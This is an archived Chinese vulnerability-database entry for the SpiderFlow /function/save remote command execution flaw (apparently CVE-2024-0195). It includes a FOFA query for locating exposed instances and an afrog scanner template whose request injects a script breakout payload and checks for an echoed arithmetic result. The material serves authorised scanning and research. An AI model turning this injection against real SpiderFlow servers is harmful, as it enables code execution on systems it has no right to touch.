---
title: 'spiderflow-save-rce: SpiderFlow save 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: spiderflow-save-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/spiderflow-save-rce.yaml
biupoc_url: https://poc.biu.life/ti/Poh8lHTC0xBp42xd5g6ouY64oO43HqQMeT40yl3yzfHfZHvW6UyieOSyc7f-Pzt3znqH-UEcubQTcGqKp_LN9r11rdCOfkvzHFbMYaN5DIzI
references:
- https://github.com/zan8in/afrog/issues/61
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/SpiderFlow-save-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1366553.html
- https://github.com/0day404/HV-2024-POC/blob/main/SpiderFlow%E7%88%AC%E8%99%AB%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E(CVE-2024-0195).md
- https://blog.csdn.net/qq_44905116/article/details/135503846
- https://github.com/gh-ost00/CVE-2024-0195-SpiderFlow
- https://www.sentinelone.com/vulnerability-database/cve-2024-0195/
- https://pentest-tools.com/vulnerabilities-exploits/spiderflow-crawler-platform-remote-code-execution_22682
- https://blog.csdn.net/qq_45240382/article/details/140525453
- https://www.cnblogs.com/hetianlab/p/17973367
---

# spiderflow-save-rce: SpiderFlow save 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Poh8lHTC0xBp42xd5g6ouY64oO43HqQMeT40yl3yzfHfZHvW6UyieOSyc7f-Pzt3znqH-UEcubQTcGqKp_LN9r11rdCOfkvzHFbMYaN5DIzI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：spiderflow-save-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

spiderflow 是一个爬虫平台，以图形化方式定义爬虫流程，无需代码即可实现一个爬虫,其中/function/save接口存在命令执行漏洞，可获取系统权限。fofa: title=="SpiderFlow"

## PoC

```yaml
id: spiderflow-save-rce
info:
  name: SpiderFlow save 远程命令执行漏洞
  author: laohuan12138
  severity: critical
  verified: true
  description: |
    spiderflow 是一个爬虫平台，以图形化方式定义爬虫流程，无需代码即可实现一个爬虫,其中/function/save接口存在命令执行漏洞，可获取系统权限。
    fofa: title=="SpiderFlow"
  reference:
    - https://cn-sec.com/archives/1366553.html
  tags: spiderflow,rce
  created: 2023/09/06

set:
  num1: randomInt(1000, 6666)
  num2: randomInt(6666, 9999)
rules:
  r0:
    request:
      method: POST
      path: /function/save
      body: id=&name=a&parameter=&script=}throw({{num1}}*{{num2}});{
    expression: response.body.bcontains(bytes(string(num1*num2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_spiderflow-save-rce-spiderflow-save-远程命令执行漏洞.yaml`](../../pocs/2025/2025_spiderflow-save-rce-spiderflow-save-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/spiderflow-save-rce.yaml
- https://github.com/zan8in/afrog/issues/61
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/SpiderFlow-save-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1366553.html
- https://github.com/0day404/HV-2024-POC/blob/main/SpiderFlow%E7%88%AC%E8%99%AB%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E(CVE-2024-0195).md
- https://blog.csdn.net/qq_44905116/article/details/135503846
- https://github.com/gh-ost00/CVE-2024-0195-SpiderFlow
- https://www.sentinelone.com/vulnerability-database/cve-2024-0195/
- https://pentest-tools.com/vulnerabilities-exploits/spiderflow-crawler-platform-remote-code-execution_22682
- https://blog.csdn.net/qq_45240382/article/details/140525453
- https://www.cnblogs.com/hetianlab/p/17973367
